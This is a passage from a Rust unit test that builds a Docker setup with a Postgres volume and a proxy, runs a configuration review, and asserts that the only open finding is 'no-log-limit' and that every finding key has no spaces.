                kind: "volume".into(),
                name: "shop_pg".into(),
                target: "/var/lib/postgresql/data".into(),
                ..Default::default()
            }],
            ..c("db", "postgres:16")
        };
        let mut s = state(None, Some(vec![proxy, db]));
        (s.version, s.source) = (Some((29, 10)), Source::Docker);
        let f = review(&s);
        assert_eq!(f.iter().filter(|x| x.is_open()).map(|x| x.key.as_str()).collect::<Vec<_>>(), vec!["no-log-limit"], "{:#?}", f);
        // every finding that needs attention has a name, without spaces
        assert!(f.iter().filter(|x| x.is_open()).all(|x| !x.key.is_empty() && !x.key.contains(' ')));
    }
}
